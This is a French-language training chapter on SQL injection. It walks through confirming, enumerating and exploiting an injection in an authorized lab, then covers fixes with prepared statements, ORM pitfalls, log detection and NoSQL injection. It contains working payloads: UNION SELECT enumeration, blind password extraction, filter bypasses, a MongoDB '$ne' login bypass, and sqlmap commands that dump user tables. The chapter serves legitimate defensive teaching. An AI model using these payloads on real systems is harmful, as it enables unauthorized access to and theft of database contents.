---
title: Injection SQL — comprendre, exploiter en lab et corriger
chapter: 3
course: web-security
difficulty: intermediate
duration: 80
tags: [web, sql-injection, sqlmap, prepared-statements, nosql, secure-coding, detection]
ceh_modules: ["Module 14 - Hacking Web Applications", "Module 15 - SQL Injection"]
objectives:
  - Comprendre le mécanisme d'une injection SQL et pourquoi elle reste si répandue
  - "Reconnaître les différents types d'injection : union, boolean-blind, time-blind, error-based, second-order"
  - Confirmer et analyser pas à pas une injection dans le lab autorisé
  - Utiliser sqlmap de façon maîtrisée à partir d'une requête capturée dans Burp
  - "Corriger par des requêtes préparées et éviter les pièges des ORM (requêtes brutes, ORDER BY)"
  - Détecter une tentative d'injection dans les journaux et durcir le compte de base de données
---

## Introduction

L'injection SQL reste, des décennies après son apparition, l'une des vulnérabilités les plus fréquemment rencontrées et les plus dévastatrices. Dans le pire des cas, elle permet de lire, modifier ou supprimer l'intégralité d'une base de données, voire d'exécuter des commandes sur le serveur. Elle appartient à la catégorie **A05:2025 Injection (A03:2021)** de l'OWASP Top 10 : la catégorie a reculé de la troisième à la cinquième place dans l'édition 2025, mais elle reste l'une des plus testées, avec un très grand nombre de CVE associées. Un recul dans le classement ne signifie pas que le risque disparaît : il signifie que d'autres familles, comme la mauvaise configuration ou la chaîne d'approvisionnement, ont progressé.

Ce chapitre combine deux regards complémentaires. Côté défenseur et développeur, tu sauras reconnaître le code vulnérable, le corriger de façon fiable et détecter les tentatives dans les journaux. Côté analyste offensif, tu comprendras comment une injection se confirme, se classe et s'exploite — **uniquement dans le lab Nyx autorisé** (cible `10.10.0.10`), afin de mesurer précisément ce que la défense doit empêcher. À la fin, tu sauras expliquer pourquoi les requêtes préparées sont la seule défense réellement fiable et comment auditer un code pour les imposer.

<LegalCallout>
Toutes les manipulations offensives de ce chapitre se pratiquent exclusivement sur les labs Nyx ou sur des cibles d'entraînement que tu es explicitement autorisé à tester (DVWA, OWASP Juice Shop, PortSwigger Web Security Academy). Tester une application réelle sans mandat écrit constitue une infraction pénale (articles 323-1 et suivants du Code pénal), même sans intention de nuire.
</LegalCallout>

## Le mécanisme d'une injection SQL

Une injection SQL survient quand une entrée utilisateur est concaténée directement dans une requête SQL sans validation ni paramétrage. Le serveur ne distingue alors plus le code que le développeur a écrit des données que l'utilisateur fournit : l'entrée est interprétée comme du SQL. C'est fondamentalement une **faille d'interprétation** où une donnée franchit la frontière qui la sépare du code.

```php
// Code VULNÉRABLE (PHP) : l'entrée est collée dans la requête
$query = "SELECT * FROM users WHERE username = '" . $_GET['username'] . "'";
```

Si l'entrée contient elle-même des caractères SQL, comme une apostrophe suivie d'une condition toujours vraie, la structure de la requête est modifiée et la logique de l'application détournée. C'est ainsi qu'un contournement d'authentification ou une extraction massive de données devient possible, sans jamais connaître de mot de passe.

```mermaid
flowchart LR
    A["Entrée utilisateur"] --> B{"Validée / paramétrée ?"}
    B -->|"Non : concaténation"| C["Interprétée comme du SQL"]
    C --> D["Structure de la requête détournée"]
    B -->|"Oui : requête préparée"| E["Traitée comme une donnée"]
    E --> F["Aucune injection possible"]
```

<CehCallout>
Pour l'examen, retiens la nature de la faille plutôt qu'une charge précise : l'injection est une confusion entre code et données. Toute entrée issue du client (paramètre d'URL, champ de formulaire, en-tête HTTP, cookie) est une donnée non fiable qui ne doit jamais être interprétée comme du code.
</CehCallout>

## Les principaux types d'injection

Toutes les injections ne se présentent pas de la même façon. Le type dépend de ce que l'application renvoie : des données directement, un simple comportement différent, un délai, ou un message d'erreur. Comprendre ces variantes est essentiel pour un défenseur, car elles expliquent pourquoi l'absence de message d'erreur ne signifie jamais l'absence de faille.

<CompareTable
  titleA="Type"
  titleB="Principe"
  rows={[
    { a: "Union-based", b: "Les résultats d'une requête arbitraire sont combinés à la requête légitime via UNION et affichés directement à l'écran" },
    { a: "Boolean-blind", b: "La page ne renvoie aucune donnée, mais son comportement diffère selon qu'une condition injectée est vraie ou fausse" },
    { a: "Time-blind", b: "Une fonction de délai fait varier le temps de réponse, révélant l'information même sans changement visible" },
    { a: "Error-based", b: "Les messages d'erreur SQL renvoyés exposent des données directement dans le texte de l'erreur" },
    { a: "Second-order", b: "Une entrée stockée sans effet immédiat est interprétée plus tard par une autre requête de l'application" },
  ]}
/>

Les injections **aveugles** (boolean et time) sont les plus instructives pour le défenseur : elles prouvent qu'une application peut être pleinement vulnérable sans jamais afficher la moindre donnée ni la moindre erreur. Se fier à l'absence de symptôme visible est donc une erreur d'audit. L'injection **second-order** (différée) va plus loin encore : une entrée malveillante est d'abord stockée sans effet, puis interprétée plus tard par une autre partie de l'application, par exemple quand une interface d'administration réutilise un champ « nom » tel quel dans une nouvelle requête. La faille ne se déclenche pas là où la donnée est saisie, ce qui la rend difficile à repérer.

Deux notions complètent ce panorama. Les **requêtes empilées** (stacked queries) consistent à ajouter, après un point-virgule, une seconde requête de modification (`INSERT`, `UPDATE`, `DROP`) ; elles échouent souvent même quand l'injection est confirmée, parce que de nombreux pilotes de connexion, notamment PHP/MySQL via `mysqli_query`, refusent par défaut d'exécuter plusieurs requêtes séparées par un point-virgule. Le **commentaire SQL** (`-- -` avec son espace final, ou `#` sous MySQL) sert à neutraliser la fin de la requête originale pour éviter une erreur de syntaxe : le repérer dans un paramètre est un indice de tentative.

## Confirmer et analyser une injection dans le lab

Toute la démarche qui suit se déroule sur la cible de lab `10.10.0.10`. L'objectif pédagogique est de comprendre le raisonnement d'un testeur, afin de saisir exactement ce que les requêtes préparées rendent impossible.

### Étape 1 — Détecter une entrée non paramétrée

Le premier réflexe consiste à insérer un caractère qui a une signification en SQL, l'apostrophe, et à observer si le comportement change. Une erreur, une page vide ou une page différente trahit une entrée interprétée.

```http
GET /produit.php?id=1' HTTP/1.1
Host: 10.10.0.10
```

```text
HTTP/1.1 500 Internal Server Error
...
You have an error in your SQL syntax; ... near ''1''' at line 1
```

On confirme ensuite avec deux conditions logiques équivalentes : une vraie et une fausse. Si `id=1 AND 1=1` renvoie la page normale et `id=1 AND 1=2` une page vide, la condition est évaluée côté base : l'injection est confirmée, même sans message d'erreur.

### Étape 2 — Compter les colonnes (ORDER BY)

Pour une injection de type UNION, il faut connaître le nombre de colonnes renvoyées par la requête d'origine. On incrémente l'index d'`ORDER BY` jusqu'à obtenir une erreur : la dernière valeur acceptée donne le nombre de colonnes.

```text
?id=1 ORDER BY 1   -> page normale
?id=1 ORDER BY 2   -> page normale
?id=1 ORDER BY 3   -> page normale
?id=1 ORDER BY 4   -> erreur : "Unknown column '4' in 'order clause'"  => 3 colonnes
```

### Étape 3 — Récupérer des données (UNION SELECT)

Avec le bon nombre de colonnes, une clause `UNION SELECT` ajoute les résultats d'une requête choisie à ceux de la requête légitime. On repère d'abord les colonnes réellement affichées à l'écran avec des marqueurs, puis on y place des métadonnées de la base. La table système `information_schema` (standard SQL) décrit toutes les bases, tables et colonnes accessibles.

```text
# Identifier les colonnes affichées (marqueurs)
?id=0 UNION SELECT 1,2,3 -- -

# Lire version et base courante dans les colonnes 2 et 3
?id=0 UNION SELECT 1,version(),database() -- -

# Énumérer les tables de la base courante
?id=0 UNION SELECT 1,table_name,3 FROM information_schema.tables
       WHERE table_schema=database() -- -
```

<TipCallout>
L'astuce du `id=0` (ou d'un identifiant inexistant) est de forcer la requête d'origine à ne renvoyer aucune ligne, pour que seules les lignes injectées par le `UNION` apparaissent à l'écran. C'est un détail qui fait gagner beaucoup de temps en lab.
</TipCallout>

### Les dialectes diffèrent

Une injection ne se « parle » pas de la même façon selon le moteur. Identifier le dialecte (via les messages d'erreur, les fonctions acceptées ou le fingerprinting du chapitre 2) conditionne la syntaxe.

<CompareTable
  titleA="Besoin"
  titleB="Selon le moteur"
  rows={[
    { a: "Version", b: "MySQL/MariaDB : version() — PostgreSQL : version() — MSSQL : @@version — SQLite : sqlite_version()" },
    { a: "Concaténer des chaînes", b: "MySQL : concat(a,b) — PostgreSQL/Oracle : a || b — MSSQL : a + b" },
    { a: "Commentaire", b: "MySQL : -- - ou # — PostgreSQL/MSSQL/SQLite : -- -" },
    { a: "Catalogue des tables", b: "MySQL/PostgreSQL/MSSQL : information_schema.tables — SQLite : sqlite_master" },
    { a: "Délai (time-blind)", b: "MySQL : SLEEP(5) — PostgreSQL : pg_sleep(5) — MSSQL : WAITFOR DELAY '0:0:5'" },
  ]}
/>

### Injections aveugles

Quand rien n'est affiché, on extrait l'information bit à bit. En **boolean-blind**, on pose une question vraie/fausse et on lit la réponse dans le comportement de la page ; en **time-blind**, on la lit dans le temps de réponse. Ces méthodes sont lentes et bruyantes, ce qui explique pourquoi elles laissent des traces caractéristiques dans les journaux (voir plus bas).

```text
# Boolean-blind : la page change selon que la 1re lettre du mot de passe est 'a'
?id=1 AND substring((SELECT password FROM users LIMIT 1),1,1)='a'

# Time-blind : le serveur attend 5 s si la condition est vraie (MySQL)
?id=1 AND IF(substring(database(),1,1)='s', SLEEP(5), 0)
```

### Contournement d'authentification

Le cas le plus parlant pédagogiquement reste le formulaire de connexion dont la requête colle directement le nom d'utilisateur. Une entrée qui ferme l'apostrophe et ajoute une condition toujours vraie fait correspondre la première ligne de la table, souvent le compte administrateur, sans aucun mot de passe. C'est la démonstration la plus directe de ce que la concaténation autorise — et donc de ce que les requêtes préparées suppriment.

## Automatiser avec sqlmap, de façon maîtrisée

Une fois le principe compris, **sqlmap** automatise toute la chaîne : détection du type, énumération et extraction. La bonne pratique n'est pas de le lancer à l'aveugle sur une URL, mais de lui fournir une **requête réelle capturée dans Burp** (clic droit → *Copy to file*), qui conserve cookies, en-têtes et méthode. On garde ainsi le contrôle du périmètre.

```bash
# Repartir d'une requête authentifiée enregistrée depuis Burp (-r), confinée au lab
sqlmap -r requete.txt -p id --batch

# Monter progressivement la profondeur des tests et cibler une technique
sqlmap -r requete.txt -p id --level=3 --risk=2 --technique=BEU --batch

# Énumérer puis extraire (après confirmation)
sqlmap -r requete.txt -p id --batch --dbs
sqlmap -r requete.txt -p id --batch -D shop --tables
sqlmap -r requete.txt -p id --batch -D shop -T users --dump
```

<CompareTable
  titleA="Option sqlmap"
  titleB="Rôle"
  rows={[
    { a: "-r fichier", b: "Repartir d'une requête HTTP capturée (méthode, en-têtes, cookies conservés)" },
    { a: "-p paramètre", b: "Restreindre le test à un paramètre précis, pour rester ciblé et discret" },
    { a: "--level / --risk", b: "Profondeur des tests (1-5) et agressivité (1-3) ; monter seulement si nécessaire" },
    { a: "--technique=BEUSTQ", b: "Limiter aux techniques voulues : Boolean, Error, Union, Stacked, Time, inline Query" },
    { a: "--tamper=space2comment", b: "Réécrire la charge pour contourner un filtrage naïf, sans en changer l'effet" },
    { a: "--batch", b: "Accepter les choix par défaut : exécution non interactive et reproductible" },
  ]}
/>

Les scripts `--tamper` montrent précisément pourquoi un WAF n'est pas une correction : ils transforment la charge (par exemple `space2comment`, `randomcase`, `between`) pour franchir un filtre de signatures sans rien changer à son effet sur la base. Et lorsque le compte SQL dispose de privilèges excessifs, comme `FILE` sous MySQL, l'option `--os-shell` peut tenter de transformer l'injection en exécution de commandes : d'où l'importance capitale du moindre privilège.

<WarningCallout>
sqlmap est un outil puissant et bruyant. Lancé sans `-p` ni périmètre, il envoie des milliers de requêtes et peut altérer des données (INSERT/UPDATE de test). On ne l'utilise que sur une cible autorisée, idéalement avec une requête précise et un paramètre ciblé. Hors lab, son usage sans mandat est illégal.
</WarningCallout>

## Contournements de filtres courants

Beaucoup d'applications « nettoient » naïvement l'entrée : elles suppriment le mot `SELECT`, bloquent les espaces ou l'apostrophe. Comprendre pourquoi ces filtres échouent est essentiel pour ne jamais les présenter comme une défense.

<CompareTable
  titleA="Filtre naïf"
  titleB="Pourquoi il échoue"
  rows={[
    { a: "Suppression simple de 'SELECT'", b: "SELSELECTECT redevient SELECT après suppression de la sous-chaîne" },
    { a: "Blocage des espaces", b: "Les commentaires /**/ ou les retours ligne encodés remplacent l'espace" },
    { a: "Liste noire de mots-clés", b: "La casse mixte (SeLeCt) et l'encodage URL/hex contournent la comparaison" },
    { a: "Échappement de l'apostrophe", b: "Dans un contexte numérique, aucune apostrophe n'est nécessaire" },
  ]}
/>

La leçon est constante : une **liste noire** se contourne toujours, une **liste blanche** et surtout un **paramétrage structurel** ne se contournent pas.

## Reconnaître un code vulnérable

La compétence défensive centrale est de repérer, à la lecture d'un code, le moment où une entrée non fiable entre dans une requête. Le signal d'alerte est la **construction dynamique d'une requête par concaténation ou interpolation de chaînes** contenant une variable issue du client.

```python
# Signaux d'alerte à reconnaître en revue de code (exemples VULNÉRABLES)
cur.execute("SELECT * FROM produits WHERE id = " + request.args["id"])        # concaténation
cur.execute(f"SELECT * FROM users WHERE name = '{nom}'")                       # f-string
cur.execute("... WHERE ville = '%s'" % ville)                                  # formatage %
```

Chacune de ces trois lignes colle une donnée dans le texte de la requête. À l'inverse, une requête paramétrée confie la valeur au pilote de base de données, qui la traite comme une donnée pure.

### Le piège des ORM

On croit souvent qu'un ORM (Django, SQLAlchemy, Hibernate, Eloquent) protège automatiquement. C'est vrai pour les requêtes construites par l'ORM, mais deux portes restent ouvertes. D'abord les **requêtes brutes** (`raw()`, `extra()`, `.query()`) où le développeur reconstruit du SQL à la main : le danger de la concaténation réapparaît intact. Ensuite les **clauses non paramétrables** : un nom de colonne ou un sens de tri `ORDER BY` ne peut pas être lié comme une valeur. Si l'utilisateur choisit la colonne de tri, il faut valider son entrée contre une **liste blanche** de colonnes autorisées, jamais la concaténer.

```python
# VULNÉRABLE : le nom de colonne vient du client et est concaténé
ordre = request.args["sort"]
cur.execute(f"SELECT * FROM produits ORDER BY {ordre}")

# CORRIGÉ : liste blanche stricte, l'entrée ne sert qu'à choisir une clé connue
COLONNES = {"prix": "prix", "nom": "nom", "date": "cree_le"}
colonne = COLONNES.get(request.args["sort"], "nom")
cur.execute(f"SELECT * FROM produits ORDER BY {colonne}")
```

<CehCallout>
Un ORM n'est pas une protection magique. La règle à retenir : il protège les **valeurs** passées par ses méthodes, pas les **identifiants de structure** (noms de table ou de colonne, sens de tri) ni le SQL brut écrit à la main. Audite systématiquement les appels `raw`, `extra`, `ORDER BY` et `LIMIT` dynamiques.
</CehCallout>

## Détecter une tentative d'injection

En production, les tentatives laissent des traces caractéristiques dans les journaux : apostrophes et mots-clés SQL dans les paramètres, pics d'erreurs `500`, requêtes anormalement lentes (signe d'une injection temporelle), ou volume inhabituel de requêtes quasi identiques (extraction caractère par caractère).

```text
# Extraits de journaux révélateurs (à reconnaître, pas à produire)
GET /produit.php?id=1%27 ...                 -> apostrophe encodée dans un paramètre numérique
GET /produit.php?id=1%20AND%20... SLEEP ...  -> motif temporel, réponse anormalement lente
POST /login  status=500 (x40 en 10 s)        -> rafale d'erreurs SQL
```

<AuditCallout>
La journalisation et la détection des accès anormaux relèvent de la catégorie **A09:2025 Security Logging and Alerting Failures** et des contrôles de journalisation de l'ISO/IEC 27001:2022 (annexe A). Un WAF ou un IDS applicatif peut alerter sur ces motifs, mais ces alertes servent à détecter, jamais à corriger la faille sous-jacente.
</AuditCallout>

## Corriger : les requêtes préparées

La seule défense réellement fiable est structurelle : séparer le code SQL des données grâce aux **requêtes préparées** (prepared statements) avec paramètres liés. La valeur fournie par l'utilisateur n'est alors jamais interprétée comme du SQL, quel que soit son contenu, parce que la structure de la requête est figée avant que la donnée n'y soit injectée par le pilote.

```php
// Code CORRIGÉ : requête préparée avec paramètre lié (PDO)
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$_GET['username']]);
```

```python
# Code CORRIGÉ : paramètre lié (Python, driver standard)
cur.execute("SELECT * FROM produits WHERE id = %s", (request.args["id"],))
```

En complément, une **validation d'entrée** stricte (un identifiant attendu numérique doit être rejeté s'il ne l'est pas) et un ORM utilisé correctement réduisent encore la surface. Mais ces mesures viennent après la règle fondamentale, elles ne la remplacent pas.

<AttackDefenseTable rows={[
  { phase: "Cause", attack: "Concaténation d'une entrée dans une requête SQL", defense: "Requêtes préparées avec paramètres liés : la seule protection réellement fiable" },
  { phase: "Structure non liable", attack: "Nom de colonne ou ORDER BY contrôlé par le client", defense: "Liste blanche stricte des valeurs de structure autorisées" },
  { phase: "Fuite d'information", attack: "Messages d'erreur SQL détaillés exposés", defense: "Désactiver l'affichage des erreurs en production, journaliser côté serveur uniquement" },
  { phase: "Limitation d'impact", attack: "Un compte SQL trop privilégié amplifie l'injection", defense: "Moindre privilège : pas de FILE, accès restreint aux seules tables nécessaires" },
  { phase: "Détection", attack: "Extraction progressive et requêtes lentes", defense: "Journaliser et alerter sur les motifs anormaux (A09), WAF en défense en profondeur" },
]} />

<AuditCallout>
Un compte de base de données applicatif ne devrait jamais disposer de droits d'administration complets. Même si une injection passait malgré tout, un compte aux droits restreints limite fortement l'impact. Ce principe de moindre privilège est un contrôle attendu par l'ISO/IEC 27001:2022 (annexe A, thème du contrôle d'accès).
</AuditCallout>

## Et l'injection NoSQL ?

<TipCallout>
Les bases NoSQL ne sont pas à l'abri. En MongoDB, une requête qui fait confiance à un objet JSON issu du client peut être détournée par un **opérateur** au lieu d'une valeur. Un corps `{"user":"admin","pass":{"$ne":""}}` demande « un mot de passe différent de la chaîne vide », ce qui est toujours vrai : c'est l'équivalent du `OR 1=1`. La défense est la même dans l'esprit : valider le **type** attendu (une chaîne doit être une chaîne, pas un objet), et refuser les clés commençant par `$`.
</TipCallout>

## Erreurs fréquentes

Le débutant confond souvent « pas de message d'erreur visible » avec « pas d'injection », alors que les injections aveugles existent précisément pour ces cas. Il se repose sur l'échappement manuel des apostrophes comme s'il s'agissait d'une défense fiable, alors que seules les requêtes préparées le sont et que l'échappement se contourne selon l'encodage. Il croit qu'un ORM ou un WAF suffit, et présente son déploiement comme une correction. Enfin, il oublie le compte SQL : une application correctement paramétrée mais connectée avec un compte administrateur reste une bombe à retardement si une seule requête échappe à la règle.

## Lab — Mise en pratique

**Environnement** : Kali Linux (terminal Nyx Shell), labs web-001 et web-002 (observation, exploitation guidée et correction), cible `10.10.0.10`

<Steps steps={[
  { title: "Détecter l'entrée vulnérable", description: "Ajoute une apostrophe à un paramètre et observe si la réponse change (erreur, page différente), puis confirme avec une condition vraie puis fausse.", code: "curl \"http://10.10.0.10/produit.php?id=1'\"" },
  { title: "Compter les colonnes", description: "Incrémente l'index d'ORDER BY jusqu'à l'erreur pour déduire le nombre de colonnes renvoyées par la requête.", code: "curl \"http://10.10.0.10/produit.php?id=1%20ORDER%20BY%203--%20-\"" },
  { title: "Lire des métadonnées via UNION", description: "Place version() et database() dans les colonnes affichées, puis énumère les tables depuis information_schema." },
  { title: "Automatiser avec sqlmap depuis Burp", description: "Capture la requête dans Burp (Copy to file) et relance-la ciblée sur le paramètre, sans monter inutilement level/risk.", code: "sqlmap -r requete.txt -p id --batch --dbs" },
  { title: "Localiser et corriger la cause", description: "Ouvre le code de la page, repère la ligne de concaténation, réécris-la en requête préparée avec paramètre lié et valide le type attendu." },
  { title: "Durcir le compte SQL", description: "Vérifie que le compte applicatif n'a que les droits nécessaires et retire tout privilège FILE ou administrateur." },
  { title: "Vérifier la correction et la détection", description: "Repasse les entrées de l'étape 1, confirme qu'elles sont traitées comme de simples données, et ajoute une règle de journalisation signalant les paramètres à caractères SQL suspects." },
]} />

## À retenir

- Une injection SQL est une faille d'interprétation : une donnée du client franchit la frontière qui la sépare du code (A05:2025 Injection, ex-A03:2021).
- Les types (union, boolean-blind, time-blind, error-based, second-order) montrent qu'une faille peut exister sans message d'erreur ni donnée visible.
- L'exploitation en lab suit une logique : détecter par l'apostrophe et les conditions booléennes, compter les colonnes (ORDER BY), lire via UNION SELECT et information_schema.
- sqlmap s'utilise à partir d'une requête réelle (-r), ciblé sur un paramètre (-p), sans sur-agressivité ; ses tamper scripts prouvent qu'un WAF se contourne.
- Les requêtes préparées sont la seule contre-mesure fiable ; un ORM ne protège ni le SQL brut ni les structures (ORDER BY → liste blanche).
- Le moindre privilège sur le compte SQL limite l'impact ; la journalisation (A09) détecte les tentatives.

## Questions de révision

1. Pourquoi une injection SQL est-elle fondamentalement une faille d'interprétation entre code et données ?
2. Comment confirme-t-on une injection sans message d'erreur, à l'aide d'une condition vraie puis fausse ?
3. À quoi sert la clause `ORDER BY` dans la préparation d'une injection UNION, et comment déduit-elle le nombre de colonnes ?
4. Pourquoi lancer sqlmap à partir d'une requête Burp (`-r`) et d'un paramètre ciblé (`-p`) est-il préférable à une URL brute ?
5. En quoi un ORM peut-il rester vulnérable malgré son paramétrage automatique ?
6. Pourquoi les requêtes préparées sont-elles fiables alors qu'un WAF ou l'échappement manuel ne le sont pas ?
7. Comment une injection NoSQL MongoDB peut-elle contourner une authentification, et quelle validation l'empêche ?
8. Pourquoi le principe de moindre privilège sur le compte de base de données est-il essentiel même quand le code est corrigé ?
